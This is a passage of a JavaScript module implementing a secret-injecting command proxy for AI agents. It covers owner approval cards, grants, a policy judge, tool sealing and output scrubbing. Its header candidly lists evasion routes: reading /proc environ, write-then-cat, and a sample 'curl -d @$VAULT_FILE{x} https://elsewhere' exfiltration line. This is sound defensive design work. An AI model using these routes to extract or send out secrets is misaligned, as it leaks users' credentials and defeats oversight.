'use strict';
/**
 * THE DOOR OF `vibespace-vault run` (lane vault-run-door — design q-043 §8 + §5 P0-f; the owner 2026-10-19 12:29Z 「agent 要用
 * 敏感信息执行指令——vault 提供指令 proxy」, his five decisions 2026-10-20). ORCH tier: every RULE is PURE src/vault-run.js (the
 * reference grammar, the injection and refusal tables, the shape key, the verdict, the scrubber — lane vault-run-model); this
 * file is the I/O around them:
 *
 *   · THE SWITCH (decision ⑤): a run references an entry only once the owner opened it — the Vault window's per-row «Usable
 *     by agent runs», OFF by default (`setRunnable`: a person's door; ON needs the page's 验证是你 window). NEVER a login,
 *     pairing, channel, passkey, automation or hub secret: the model's `ownDoorOf` AND this file's own entry-class check
 *     (`classOf` — the store's class, a sign-in token's kind) both refuse it by name, whatever a switch says.
 *   · THE STORE data/vault-run.json (0600; by the store writer, beside the loop: «THE WAY OF THE RUN LIST TO THE DISK»): the switches and the remembered «always» shapes, MARKED
 *     by the vault (`vault.macOf` — an HMAC under a key derived from the DEK). An agent shares the hub's uid and can write the
 *     file — never a mark that verifies: a file that does not verify reads as EMPTY (every entry closed, no «always»), said
 *     in the audit. Read and written only while the vault is unlocked; an 8-hour «always» lives in memory only (a lock ends it).
 *     The body carries a GENERATION: a copy older than one this hub read or wrote is a replay — read as empty too. Switching an
 *     entry OFF drops every «always» and seen shape that names it.
 *   · THE OWN ROAD (lane vault-agent-own — the owner 2026-10-26: 「它自己存的使用为啥还要我的允许？」): an `agent:` entry the CALLER
 *     made (PURE `ownsAgentEntry` — its scope is this conversation, by its registered or its durable id) is open to its runs BY
 *     CONSTRUCTION: no switch, no grant, no card (`allowedBy: 'own'` on its run line; its use line, the scrubber, the refusal
 *     tables, the bounds and the lock all stay). A value the hub MINTED asks ONCE PER HOST when a run names a host other than the
 *     one it was minted `--for` — the card names both; the owner's 允许 is that host's PASS for that entry (memory only — a lock
 *     ends it). The Vault window shows no switch on an agent row (`rowFacts` own); `list` names the caller's own entries; a
 *     `request` for one answers `already: 'own'`. Another conversation's agent entry stays refused (`use_not_granted`).
 *   · THE CARD (decisions ② ④; exit-proxy's ask: one per conversation × shape, 60 s, the For-you item and the ask ONE state,
 *     a full tray ⇒ `ask_unfiled` at once, a second run of a shape whose card is up ⇒ `ask_pending`): 允许一次 / 此形状总是 /
 *     拒绝. A CLUSTER instance asks for every run without a live «always»; a LOCAL one asks the first time a shape runs and
 *     allows it after one 允许 (`seen`, this unlock — never after «Allow for 1 hour», lane vault-standing-request r8: the
 *     window is that conversation's memory, every use in it noticed, its end asks again). The card shows the whole command (references — never a value), the
 *     secrets, how each is given, the PROGRAM that runs (its real path — said when an agent could have written it), the hosts,
 *     the folder, the templates and what «this shape» means; 此形状总是 needs the
 *     second password again (the page's 验证是你 window, opened in the press's own task — the route checks it) and is not
 *     offered for a shell, an interpreter or a tool whose destination is unknown. An allow re-checks the item (open, this
 *     ask's, the very detail it showed) — a changed item runs nothing (`ask_changed`).
 *   · THE RUN: the HUB spawns the child — argv[0] resolved on agentEnv()'s PATH (a bare name is never looked up in the cwd)
 *     and realpath'd, refused by the typed name AND the resolved one; the cwd inside the conversation's project folder, the
 *     temp folder or ~/Downloads (exit-transfer's fence); env = agentEnv() + the agent's plain env + the injected values;
 *     each file 0600 (O_EXCL | O_NOFOLLOW) in a 0700 directory `vs-vault-run-<rand>` under $XDG_RUNTIME_DIR, SHREDDED and
 *     unlinked once the child is gone; stdin = the value + a newline, closed at once; NEVER argv (the model refuses it); its
 *     own process group; a hard timeout (120 s by default, ≤ 600 s: SIGTERM, then SIGKILL 5 s later); stdout and stderr
 *     through ONE streaming scrubber per run, fed in arrival order (a StringDecoder each → createRunMasker: the value in every
 *     spelling of vault-run.js's FORMS over ONE window — a value split between the two pipes is seen whole; lane
 *     vault-scrub-forms), ≤ 2 MiB together — VALUE-based only (round 21: the name-based secret-shapes rules never run over a child's own output). ONLY that reaches the
 *     agent. A stream CUT (the bound, the timeout, a lock, the caller gone) never flushes the scrubber's held tail: a value
 *     begun there is dropped whole.
 *   · A RUN ENDS WHOLE (the security review): when its child is gone, the child's process group is SIGKILLed (a backgrounded
 *     `cmd &` holds the value in its environ) and so is every process still carrying the run's MARK (`VS_RUN_MARK`
 *     in its environ — a descendant that left the group: setsid, a double fork), found by a fresh /proc scan. A run folder
 *     carries its hub's identity (`.owner`, src/proc-identity.js): the boot sweep shreds only the folders of a hub that is
 *     GONE, after ending the processes that still carry their mark (another hub on the box keeps its runs).
 *   · THE LOCK (decision ③): a lock act ends every running child BY NAME (its process group: SIGTERM, SIGKILL after the
 *     grace — then the end above) and the agent's answer is `vault_locked`; its run files are shredded AT ONCE; every card
 *     up settles `vault_locked`; the seen shapes and the 8-hour «always» go with it — and (lane vault-manual-and-lock) every
 *     open REQUEST is withdrawn `vault_locked` and every GRANT ends (one of the lock's four consequences, test-vault-engine's
 *     census). A locked vault refuses before anything is read and notes WHO it stopped (the vault's one helper).
 *   · THE REQUEST AND ITS GRANT (lane vault-manual-and-lock — design q-043 D4 + D3 ⑤): an agent whose entry is closed asks
 *     the owner for it WITH ITS PURPOSE (`request`: ONE For-you ask naming the agent, the entry and the purpose — it waits for
 *     nobody and never expires; a second request for the same conversation × entry while one is open ⇒ `request_pending`).
 *     The owner's answer (允许一次 / 8 小时 / 拒绝 — a person's door) writes a GRANT ROW in THIS door, the «always» rows' shape
 *     `{conv, key: null, entries, until, at, by}` + `once` and the purpose — memory only, ≤ 8 hours: it opens that entry for
 *     THAT conversation's runs as the per-row switch opens it for everyone (the shape card still shows each new command); a
 *     once-grant is spent before its run starts. The run's use line carries the grant's purpose.
 *     THE CAP (B-4934, q-043 verify L2): 8 open requests PER CONVERSATION (`too_many_requests`) and, hub-wide, 32 CONVERSATIONS
 *     asking at once (the 33rd ⇒ `too_many_askers`) — a count of callers, never of requests, so one conversation's many open
 *     questions never refuse another's first. More than 8 conversations asking ⇒ ONE Vault notice in For you «N conversations
 *     are asking» (re-worded as N moves; closed at 8 or fewer, at a lock, at a boot).
 *   · THE USE LINE (lane vault-manual-and-lock — the use law's seam): every run that ran, and every refusal past the plan, is
 *     ALSO one `vault-use` line per entry through the engine's ONE writer (`noteUse`: door `run`, the conversation, the
 *     purpose, the outcome, the run's receipt) — what `vibespace-vault uses` reads back for that conversation.
 *   · THE AUDIT: ONE `vault-run` line in data/vault-audit.jsonl per run and per refusal past the parse — the actor, the
 *     entries (references), the shape (its id and its key, secret-shapes'd), the tool, the hosts, the injection, the verdict,
 *     the exit code, the time, the scrubbed bytes, and the scrubbed heads of the command and of each stream (≤ 4 KiB) — NEVER
 *     a value, never another conversation's name.
 *
 *   · A STANDING APPROVAL (lane vault-use-grants, the owner 2026-10-27 「每个密码请求都要我同意太麻烦了！」): the grant door
 *     `vault-use` (src/vault-use-grant.js over the ONE grant model; written by src/server/vault-use-grants.js) names WHO may use
 *     an entry, FOR WHICH HOSTS, UNTIL WHEN. It is asked BESIDE the verdict, never inside it: a member of the grant counts the
 *     entry OPEN for its runs (as the switch does for everyone), and when the verdict would draw a card and EVERY entry of the
 *     run is admitted for every host the run's shape names (a destination the shape can tell — never a shell, an interpreter,
 *     a config file, a tool naming no host, a program an agent could have written), the run goes with NO card — its run line
 *     `allowedBy: 'grant'` + the grants' ids, each use line its grant. Outside the grant's hosts the card is drawn and says so
 *     («a standing approval exists … this run is outside it: host Y»); its «Always» WRITES the grant (this conversation ×
 *     these hosts × the TTL — the same row the Vault window's «谁可以用…» edits) and, on a wider host, widens it. The «always»
 *     rows data/vault-run.json kept before (command shapes) are CARRIED into grants at the first verified read (the store is
 *     marked: it can be judged only unlocked) — ONE mechanism, not two.
 *   · THE POLICY JUDGE (R4, default OFF — `vault.policyJudge`): an entry may carry the owner's POLICY (his words: the hosts, the
 *     verbs, what it is for — kept in this file's marked store, so an agent cannot write one). A run that would draw its card,
 *     is not admitted by a grant, and whose every entry has a policy is asked of the decision API (`policyJudge` → the ONE
 *     caller decision-engine `judge('vault-use-policy', …)`) with the CARD's facts — the command (references), the program,
 *     the hosts, a template's text, what the entry is for — never a value. A probability ≥ the model's threshold runs it
 *     (`allowedBy: 'policy'`) and files ONE For-you record «approved by the policy judge · HH:MM · why» whose door opens the
 *     entry's row, where 「Revoke」 makes that command ask again next time; a no, no answer, an error or an unavailable judge
 *     FALLS BACK TO THE CARD (fail closed — the card says the judge's answer), never to a silent run. A yes holds for what stands
 *     when it comes: the switch, each entry's words, a Revoke of the shape, the entries and the lock are asked again (`policyStands`),
 *     and behind each wait until the program starts (`unjudged`).
 *
 * WHAT IT IS NOT — §8.6, THE THREE HOLES, said where the door is:
 *   ① the child runs under the agent's uid: the agent can read /proc/<child>/environ and the 0600 file while the child lives.
 *     Short-lived, env before a file, audited — hygiene and an audit boundary, NOT isolation (q-040's per-run uid closes it;
 *     the HUB spawns, never the CLI, so nothing here changes shape when it lands);
 *   ② a tool can SEND the value elsewhere (`curl -d @$VAULT_FILE{x} https://elsewhere`): the card shows the hosts and the whole
 *     command, a destination-unknown tool gets no «always»; the egress fence is P1 (vault-run-egress);
 *   ③ THE SCRUBBER IS A SIEVE: it reads the child's stdout and stderr in the spellings a real tool prints by itself —
 *     a custom encoding, compression, encryption, a hash or the last four characters pass it, and a value the tool WRITES TO A FILE that the agent then reads with its own shell
 *     never meets it. WRITE-THEN-CAT IS ACCEPTED AND AUDITED (the run's line names the command, the folder and the entries) —
 *     not closed; the copy / print / pack tools are refused by the model already.
 */
const fs = require('fs');
const { readWholeSync, readWhole } = require('../read-exact.js');   // r7700: the hub's one counted reader (the short-read law)
const os = require('os');
const path = require('path');
const crypto = require('crypto');
const { spawn } = require('child_process');
const { Worker } = require('worker_threads');   // THE SCAN OFF THE LOOP (lane lg-vault-file, 主开发 r1505 / r1573): one scrubber worker a run
const { trackWorker } = require('../worker-memory.js');   // the memory census: every worker of the server process answers its heap
const { StringDecoder } = require('string_decoder');
const VR = require('../vault-run.js');
const VI = require('../vault-inventory.js');
const VK = require('../vault-kinds.js');   // row B-0b6d: the kind table's one predicate (a user name is never masked)
const VF = require('../vault-file.js');   // PURE (lane lg-vault-file, B-0830): a FILE entry's mask set and words
// round 12 (BLOCKER): "the agent cannot write it" is OWNERSHIP, never mode bits — a path is the hub's to trust only when ROOT owns
// it (st.uid === 0) AND it has no group/other write bit; a uid-owned path is one the agent (= the hub's uid) can chmod and replace.
// statSync FOLLOWS symlinks (the unit bakes the PATH string; an agent cannot insert a link into a root-owned string; /bin → usr/bin
// resolves to root). Injectable into create() as `isRootOwned` so a test, which cannot chown a scratch binary to root, can model a
// root-owned install; the REAL rule is driven on real paths in test-vault-run ⑫.
const rootOwnedNoWrite = (p) => { try { const st = fs.statSync(p); return st.uid === 0 && (st.mode & 0o022) === 0; } catch { return false; } };
const isDirReal = (p) => { try { return fs.statSync(p).isDirectory(); } catch { return false; } };
// the tool DIGEST, streamed (never a sync read of a 42 MB binary on the event loop) → sha256 hex, or null if unreadable
function sha256File(p) { return new Promise((res) => { try { const h = crypto.createHash('sha256'); const rs = fs.createReadStream(p); rs.on('error', () => res(null)); rs.on('data', (d) => h.update(d)); rs.on('end', () => res(h.digest('hex'))); } catch { res(null); } }); }
// the tool DIGEST over an ALREADY-OPEN fd (round 13): hash and exec are ONE open file — the door hashes the inode this fd holds
// and exec's that SAME inode via /proc/<pid>/fd, so a swap of the PATH between the hash and the spawn cannot change what runs.
// Streamed (never a sync read of a 42 MB binary on the event loop); autoClose false so the fd survives the hash for the exec.
function sha256Fd(fd) { return new Promise((res) => { try { const h = crypto.createHash('sha256'); const rs = fs.createReadStream(null, { fd, start: 0, autoClose: false }); rs.on('error', () => res(null)); rs.on('data', (d) => h.update(d)); rs.on('end', () => res(h.digest('hex'))); } catch { res(null); } }); }
// round 13 (BLOCKER): a directory is the hub's to put on the child PATH only when it RESOLVES (realpathSync) to a real path whose
// EVERY component — root to leaf — is a root-owned dir with no group/other write. r12 kept the agent's PATH-entry STRING after a
// check that FOLLOWS symlinks, so ~/.local/bin -> /usr/bin passed and was kept BY NAME, then re-pointed to an agent dir after the
// spawn (gh's git/pager child then resolved through the link into the agent's dir with the token). Here we bake the RESOLVED path
// (/usr/bin, never the link name) and require every ancestor root-owned, so no component the agent owns can be swapped under it.
const chainRootOwned = (p) => { const parts = String(p).split('/'); let cur = ''; for (let i = 1; i < parts.length; i++) { cur += '/' + parts[i]; if (!rootOwnedNoWrite(cur)) return false; } return true; };
const sealDirReal = (d) => { if (!d || d[0] !== '/') return null; let real; try { real = fs.realpathSync(d); } catch { return null; } return (isDirReal(real) && chainRootOwned(real)) ? real : null; };
// round 14 (BLOCKER): the fd pins WHICH inode runs; ROOT ownership pins WHAT is in it. A pinned tool runs with a minted value ONLY
// when its realpath chain is root-owned (chainRootOwned) AND the OPEN fd's inode is root-owned with no group/other write (fstat) —
// so the inode the door hashes and exec's cannot be rewritten IN PLACE by the agent. A uid-owned tool is NEVER pinnable: r13's fd
// exec'd the agent's CURRENT bytes after an in-place rewrite (O_RDONLY and /proc/<pid>/fd pin the inode, never its content).
const fstatRootOwned = (fd) => { try { const st = fs.fstatSync(fd); return st.uid === 0 && (st.mode & 0o022) === 0; } catch { return false; } };
const fstatOf = (fd) => { try { return fs.fstatSync(fd); } catch { return null; } };
const sealedToolReal = (p, fd) => chainRootOwned(p) && fstatRootOwned(fd);
// round 14 (MINOR): does `git` (gh's child) live on a sealed PATH? resolved ONCE at boot over the sealed dirs, never per spawn.
const probeGitReal = (dirs) => dirs.some((d) => { if (!d) return false; try { return fs.statSync(path.join(d, 'git')).isFile(); } catch { return false; } });
// round 13/14: the open-inode exec road uses /proc/<pid>/fd (Linux). Where it is absent (macOS) a SEALED (round 14: root-owned)
// pinned tool is exec'd by path instead — a root-owned inode cannot be swapped by the agent, so the path is as safe as the fd; a
// uid-owned pinned tool is tool_not_sealed regardless (never exec'd on an inode the agent can rewrite). The hub is Linux.
const HAS_PROC_FD = (() => { try { return fs.existsSync('/proc/' + process.pid + '/fd'); } catch { return false; } })();
const VB = require('../vault-blocked.js');
const SS = require('../secret-shapes.js');
const HC = require('../hidden-chars.js');
const HOLD = require('../store-read-hold.js');   // r3002 (d): the grant ends under the store-read law
const SR = require('../store-read.js');   // PURE (B-f276): what ONE read of a store answers — B-a14b: the grant ends read at the start
const DOOR = require('../mount-door.js');   // B-afc4: a blocked storage path is answered by name, never read (a cwd, a tool, a template)
const PI = require('../proc-identity.js');   // a run folder's hub: its identity, never a bare pid (the boot sweep)
const MC = require('../mark-carriers.js');   // row B-6bb9: what a run left behind is looked for in its own process, never on this loop
MC.useStarter(require('./child-starter.js').childStarter());   // … which the starter starts, never a fork of the hub
const TRAIL = require('./trail.js'), WHO = require('./who-acts.js');   // the book of decisions: which card a right was given by, and what is put back by nobody's act
const GS = require('./grants-store.js');
const { landing, unasked } = GS;   // B-574d: a step behind the grants' landing; a write that is no act of the request it runs in
const VUG = require('../vault-use-grant.js');   // lane vault-use-grants: PURE — a standing approval's verdict and the card's words
const SB = require('./stored-by.js');   // row B-f2ad: the one ask of the ids conversations have had, for all that an agent stores
const PW = require('../vault-paste.js');   // lane vault-entry-description: PURE — an entry's words toward an agent (agentEntryWords: the belt)
const TA = require('../team-answer.js');   // row B-5418: PURE — whom a lasting answer lets use an entry, where the one who asked is of a team
const GM = require('../grant-model.js');   // lane vault-standing-request: PURE — a command token's one spelling (commandListOf / commandKeyOf)
const DM = require('../decision-model.js');   // lane vault-use-grants (R4): PURE — the policy's spelling, its question, the threshold

const SETROW_RAW = new WeakMap();   // lane vault-use-grants round 9: useGrants instance → its UNWRAPPED setRow, so a second door built over the same instance (a test's `mk()`) re-uses the one wrapper and gets the true raw writer for its rollback — held OFF the instance in a WeakMap (an underscore-prefixed property assignment on it would read as a session field to the test-session-schema census)
const ACTION_TYPE = 'vault-run-ask';
const REQUEST_TYPE = 'vault-grant-ask';      // lane vault-manual-and-lock: an agent's request for an entry (its For-you ask)
const PASTE_TYPE = 'secret-request';         // B-a14b's last remainder (r1823): src/server/vault-paste-door.js's request — its record keeps a PASTED grant's facts (a start ends it «restart»)
const PURPOSE_MAX = 200;                     // the request's purpose, in the agent's own words (one line)
const GRANT_MS = 8 * 3600e3;                 // a grant lives ≤ 8 hours (once: until its run; 8h: every run) — and never past a lock
const GRANT_ANSWERS = Object.freeze(['once', '8h', 'deny', 'standing']);   // lane vault-standing-request: + `standing` — the answer of a STANDING request (`request --standing`), never of a plain one (and once / 8h never of a standing one)
const SCRIPT_PIN_MAX = 1024 * 1024;   // lane vault-standing-request: a command shape pins its script by the sha256 of its bytes — a script over 1 MiB is no shape (the card asks each run)
// B-4934 (q-043 verify L2): the hub-wide bound counts CONVERSATIONS, not requests — 64 requests hub-wide let eight
// conversations × 8 open asks fill the table, and a ninth conversation's honest first ask answered too_many_requests
const REQUESTS_PER_CALLER = 8, REQUEST_CALLERS_MAX = 32;
const ASKING_LINE_OVER = 8;                  // more conversations than this asking at once ⇒ ONE Vault notice «N conversations are asking»
const VAULT_INBOX_KEY = 'vault';             // the For-you bucket the vault's own notices file under (src/server/vault-hooks.js)
const ASKING_TEXT = `More than ${ASKING_LINE_OVER} conversations are asking to use stored secrets`;   // the store's dedupe key (one row; N rides its words)
const ASKING_KEY = '{n} conversations are asking to use stored secrets';
const ASKING_DETAIL = 'Each conversation asks on its own card in For you. This line goes when 8 or fewer are asking.';
const REQUEST_QUIET_MS = 10 * 60e3;          // a Deny (or the card dismissed) quiets that conversation × entry 10 minutes (the automation card's rule)
const USE_SKIP = new Set(['owner_unread', 'ask_pending', 'too_many_runs', 'spawn_failed', 'run_path_unsafe', 'tool_not_sealed', 'git_not_on_seal', 'two_hosts', 'bad_host', 'url_userinfo', 'storage_blocked']);   // a wait or the hub's own failure before any child ran — not a use's outcome (a child that ran is always one)
const STORE_FILE = 'vault-run.json';
const MARK_LABEL = 'vault-run-store-v1';
const RUN_DIR_PREFIX = 'vs-vault-run-';
const OWNER_FILE = '.owner';                 // the run folder's hub identity { pid, starttime, bootId }
const BOOK_MS = 10000;               // row B-574d: the judge is asked once its count of the hour is on the disk; not by then ⇒ the card asks, as before
const LOOK_AGAIN_MS = 30000;         // row B-6bb9: a mark whose processes could not all be read is looked for once more
const MARK_ENV = 'VS_RUN_MARK';      // every child of a run carries its folder's name here (the end's /proc scan)
const SEAL_NOWHERE = '/nonexistent/vibespace-vault-run';   // round 11 (BLOCKER): a runSeal tool's HOME / config dir / XDG — a path the hub uid CANNOT create (/ is root-owned on every hub) and so can never hold a planted config.yml / hosts.yml / .gitconfig; gh 2.102.0 runs an allowlisted verb on an env token with no config dir at all (wire-proven), so the seal is a place NOBODY can write, not a relocation
const ARGS_MAX = 65536, CWD_MAX = 4096;      // the request's words (the review: an unbounded value stalled the loop)
const STORE_MAX = 1024 * 1024;               // data/vault-run.json read bounded (a FIFO / a huge file never stalls the hub)
const KILL_GRACE_MS = 5000;
const FILE_READ_MS = 30000;                  // lane lg-vault-file cure round 3: a sealed file's read that has not answered by then ⇒ file_unreadable (the run's slot given back)
const PIPE_GRACE_MS = 2000;                  // after the child's exit, a pipe a stray still holds is cut (the answer never waits on it)
// THE SCAN OFF THE LOOP (lane lg-vault-file, 主开发 r1505 / r1573): a run's output is scrubbed in ONE WORKER A RUN
// (src/server/vault-run-scrub-worker.js), never on the hub's main loop — the loop decodes a read, posts it and appends
// what comes back, in order.
// - THE BOUND IS ON SILENCE, not on a lawful run's work: a worker that owes a reply and gives none for SCRUB_SILENCE_MS is
//   lost; every reply resets the clock, so a costly run that keeps answering works as long as its figures allow.
// - WHAT IS POSTED AND NOT YET ANSWERED is bounded by the run's own output cap (VR.OUTPUT_MAX_BYTES: take() posts nothing
//   past it), never by a queue that grows with a flood.
// - A LOST WORKER (dead, or silent past the bound) WITHHOLDS: what it had not answered, and everything after, is under
//   the cut's placeholder with SCRUB_GONE_WORDS by name, and the record says `withheld: 'scrub_worker_gone'`. Never raw,
//   never a fallback to the loop.
// - A worker that cannot start refuses the run by name (spawn_failed: the scrubber could not start) before the child spawns.
// - No worker outlives its run: it is ended at its end on every road (ended, refused, timed out, the caller gone, the lock,
//   the hub's exit through closeAll). The run's values are handed to it once (one message, before the child spawns) and go
//   with it; the door's own copies live as long as the run's objects, as for the spawn (the values map until the end, the
//   child's env), never longer.
// - Its starts are counted with the runs against the caps (a burst never starts more workers than may run), and it runs at
//   the hub's priority: the child is lowered (B-7f18), its scrubber is not — the scan is bounded by the run's figures.
const SCRUB_SILENCE_MS = 10000;
const SCRUB_WORKER_FILE = path.join(__dirname, 'vault-run-scrub-worker.js');
const SCRUB_GONE_WORDS = '\n[vault: this stretch of the output is withheld — its scrubber stopped (scrub_worker_gone)]\n';
const HEAD_MAX = 4096;               // bytes of a head on the audit line (the command, each stream)
const DETAIL_MAX = 8000;             // the For-you store's detail bound — a card that would be cut is refused (what you approve is what runs)
const SETTLED_MAX = 256;
const LATE_TTL_MS = 24 * 3600 * 1000;   // lane vault-agent-own r20b: a late card (an expired run card the owner may still allow one run) lives 24 h
const RUNS_MAX = 16, RUNS_PER_CALLER = 4;
// THE HTTP status of each answer (src/routes/vault.js reads it) — a refusal is a 4xx by name; a run that ran is 200 whatever its exit
const STATUS = Object.freeze({
  vault_not_set_up: 409, vault_locked: 423, bad_flag: 400, bad_reference: 400, bad_env_name: 400, duplicate_name: 400, no_command: 400,
  cmd_too_long: 400, no_reference: 400, template_unread: 400, template_too_long: 400, hidden_chars: 400, card_too_long: 400,
  env_refused: 403, argv_refused: 403, tool_prints_secrets: 403, tool_wraps_another: 403, tool_has_its_own_door: 403, tool_not_sealed: 409, two_hosts: 409, bad_host: 400, url_userinfo: 403,
  entry_has_its_own_door: 403, entry_unknown: 404, entry_not_runnable: 403, grant_expired: 403, entry_too_short_to_mask: 403, use_not_granted: 403, run_not_admitted: 403,   // B-a14b: + grant_expired · B-bc3b: + run_not_admitted
  file_needs_file: 400,   // lane lg-vault-file: a FILE entry used other than as a file
  file_too_large_for_a_run: 413,   // 主开发 r4378: the files a run names are past what a run can carry (THE FILE FIGURE)
  file_missing: 500, file_damaged: 500, file_unreadable: 500, file_moved: 409,   // lane lg-vault-file cure: a sealed file that cannot be opened, said by name (was «entry_unknown»)
  job_no_use: 403, owner_unread: 503, owner_not_shown: 409, device_road_later: 403, cwd_refused: 403, template_refused: 403, tool_not_found: 404, unauthorized: 401,
  ask_pending: 409, ask_denied: 403, ask_expired: 403, ask_unfiled: 503, ask_changed: 409, ask_redrawn: 409, ask_saving: 409, not_written: 500, restore_failed: 500, caller_gone: 410, too_many_runs: 429,   // r4: + ask_redrawn (the card drawn again at the press) · restore_failed (a partial write not put back — by name)
  spawn_failed: 500, run_unanswered: 500, store_held: 503, failed: 500, storage_blocked: 503, request_too_large: 400, run_path_unsafe: 500, git_not_on_seal: 500,
  request_pending: 409, request_quiet: 429, purpose_required: 400, purpose_too_long: 400, too_many_requests: 429,   // lane vault-manual-and-lock
  too_many_askers: 429,   // B-4934
  scope_required: 400, command_unreadable: 400, command_has_hosts: 400, standing_bad_host: 400, command_not_pinnable: 400, standing_bad_tool: 400, tool_required: 400,   // lane vault-standing-request (+ r2)
});
// the door's sentence for the run's storage (a PARKED mount's own words when it is one — B-5ce7's cure), + where and that nothing ran
const storageWords = (p) => `${DOOR.sentenceFor(p)} (the run's folder, its program or a template is on it) — nothing ran`;
// r2161 (c): a lock that lands while a FINISHED child's output is scrubbed — the command RAN; a tool that cannot be repeated must not be run again blindly
const LOCKED_AFTER_RAN = Object.freeze({   // 主开发 r2229: the words name how the child ended before the lock (its timeout, its caller leaving, or its own end)
  end: VB.agentWords('the command RAN to its end before the lock — do not run it again blindly; its output after the lock is withheld, and a new run waits until a person unlocks it on this instance\'s page'),
  timeout: VB.agentWords('the command RAN until its timeout stopped it, before the lock — do not run it again blindly; its output after the lock is withheld, and a new run waits until a person unlocks it on this instance\'s page'),
  gone: VB.agentWords('the command RAN until its caller left, before the lock — do not run it again blindly; its output after the lock is withheld, and a new run waits until a person unlocks it on this instance\'s page'),
});
const MORE_WORDS = Object.freeze({
  ask_saving: 'the answer to this card is being saved: one moment',   // B-574d
  store_held: 'the vault\'s run store (data/vault-run.json) could not be read, so it is HELD: nothing was changed and nothing is written over it; it is read again by itself — try again in a minute',   // 主开发 r2920
  run_unanswered: 'the command RAN, but its answer could not be written: its output is lost — do not run it again blindly; its receipt and its use are recorded',   // r1919 (2)
  file_needs_file: VF.WORDS.file_needs_file,   // lane lg-vault-file (B-0830)
  file_too_large_for_a_run: VF.WORDS.file_too_large_for_a_run,   // 主开发 r4378 (a): the run's reply names the file, its lines and the figure (tooLargeForARunWords)
  file_missing: VF.WORDS.file_missing, file_damaged: VF.WORDS.file_damaged, file_unreadable: VF.WORDS.file_unreadable, file_moved: VF.WORDS.file_moved,   // the cure: each with its door
  hidden_chars: 'the command holds characters that show differently than they run (control or direction marks) — refused',
  card_too_long: `the card that shows this run to the user would be cut (over ${DETAIL_MAX} characters) — a shorter command or template`,
  owner_unread: 'which conversation stored this value is not known just now: VibeSpace is still reading its Task Group list, which keeps the earlier ids of a conversation. It is read again within a few minutes — run the same command again then; nothing ran',   // row B-c902
  owner_not_shown: 'VibeSpace cannot tell that this conversation stored this value: it stands under an id the conversation may have had before, and what is kept of its earlier ids does not show whose the value is. Store the value again (`vibespace-vault put`) and use the new reference, or ask the user to share this one with this conversation («Who may use it…» on its row); nothing ran',   // …主开发 r16643: a change learned at an update, or fallen to the bound
  unauthorized: 'only a conversation\'s own session token runs a command with a stored secret',
  storage_blocked: storageWords(''),
  request_too_large: `the run's words are over ${ARGS_MAX} characters or its folder over ${CWD_MAX} — refused before anything is read`,
  failed: 'the run door failed — nothing ran',
  run_path_unsafe: 'no directory on the hub PATH is safe to run this tool from — none is a root-owned system directory (every one is missing, or owned by this user, who could plant a program there) — nothing ran',   // round 11 (MAJOR 2) / round 12 (BLOCKER): a runSeal tool whose sealed PATH (ROOT-OWNED dirs only) came out empty
  git_not_on_seal: 'this gh command drives git (a clone / fork / push / checkout), but git is not on a root-owned PATH directory — a git loaded from a directory this user can write could run the agent\'s own program with the minted value in its environment; install git where only root writes (`sudo apt install git`); nothing ran',   // round 15 (MINOR): a git-DRIVING gh verb on a hub whose sealed PATH lacks git (gh api / issue list never run git and are NOT refused)
  tool_not_sealed: 'this tool lives in a directory this user can write, so its program could be replaced after the hub hashed it (the fd pins WHICH file runs, root ownership pins WHAT is in it) — a tool that runs with a minted secret must live where ONLY root writes: /usr/bin or /usr/local/bin (`sudo apt install gh`); nothing ran',   // round 14 (BLOCKER): a uid-owned pinned tool is unsealed — r13's fd exec'd the CURRENT bytes after an in-place rewrite
  // B-bc3b: a run naming an entry the user SHARED with this conversation is admitted ENTRY BY ENTRY and never draws a card; the
  // door prefixes the entry it names and why that one is not admitted
  run_not_admitted: 'a run that names an entry the user shared with this conversation is judged entry by entry and never draws a card — run that entry on its own (it draws its own card), or without the shared entry; nothing ran',
  two_hosts: 'this command names two different hosts it could contact (a URL in a positional vs -R / GH_HOST or a repo spec) — a sealed credential tool homes the token to ONE host, so which one receives it cannot be told; name a single host — nothing ran',   // round 16 (BLOCKER): a <url> positional whose host differs from the routing host is two route hosts
  bad_host: 'a host this command would CONTACT does not parse — an empty or malformed name in a host list (`-h ,db.example.com`), or a URL the WHATWG parser rejects yet the tool still dials (an out-of-range port `https://evil.test:99999/`, a non-DNS name, a label over 63 or a name over 253 chars); name each host plainly — nothing ran',   // round 16 (MINOR) + round 19 (item 1 BLOCKER): a routing value that normalises to null — a bad host-list entry OR a located URL token the parser rejects (urlHostsBad) — never reaches the verdict as «null»; a rejected token is bad_host, never a dropped host (Go/curl would dial it)
  url_userinfo: 'a URL on this command line carries a user[:password] before the host (`https://user@host/…`) — a credential-carrying URL can disguise which host the tool really contacts (the userinfo runs up to the last `@`, not the first), and a stored secret is never routed by one; write the host plainly and pass any credential with --env / --file — nothing ran',   // round 18 (item 1): a URL\'s host is what the WHATWG parser says; a userinfo URL is never a route
  // lane vault-manual-and-lock: the request's own codes
  request_pending: 'you already asked the user for that entry — the question waits in their For you tray; `vibespace-vault uses` shows the answer when it comes',
  purpose_required: 'say what the entry is for: vibespace-vault request <vault://…> --for "<what you will run with it, and why>"',
  purpose_too_long: `the purpose is one line of at most ${PURPOSE_MAX} characters`,
  too_many_requests: `this conversation already has ${REQUESTS_PER_CALLER} questions waiting on the user — wait for their answers (\`vibespace-vault uses\` lists them)`,
  too_many_askers: `${REQUEST_CALLERS_MAX} other conversations are waiting on the user's answers already — nothing was filed; ask again once some are answered`,   // B-4934
  request_quiet: 'the user said no to that a moment ago — do not ask again for 10 minutes; do other work',
  // lane vault-standing-request: a STANDING request's own codes
  scope_required: 'a standing request names what it is for: --host <host>[,<host>…] (the hosts its commands connect to) and/or --command "<program> <script or first argument>" (a program whose destination VibeSpace cannot read)',
  command_unreadable: 'that --command could not be read as a program and its script — name the program and its first argument as you run them (e.g. --command "python3 transcribe.py"), from the folder you run them in; the script must be a file of at most 1 MiB, and a shell or interpreter needs a script (never -c / -e / -m)',
  command_has_hosts: 'that program is one whose destination VibeSpace reads from the command — ask with --host <the hosts it connects to> instead of --command',
  standing_bad_host: 'a --host is a host name or address the command connects to (e.g. api.openai.com) — never «any host», never a URL with a path',
  command_not_pinnable: 'inline code / module runs cannot be pinned to a shape — write the code to a file and run that',   // r2 (MAJOR 2): the request's words name the door it met
  standing_bad_tool: 'a --tool is the CLI a wildcard host is for — one whose destination VibeSpace reads from its command (curl, gh, aws …)',
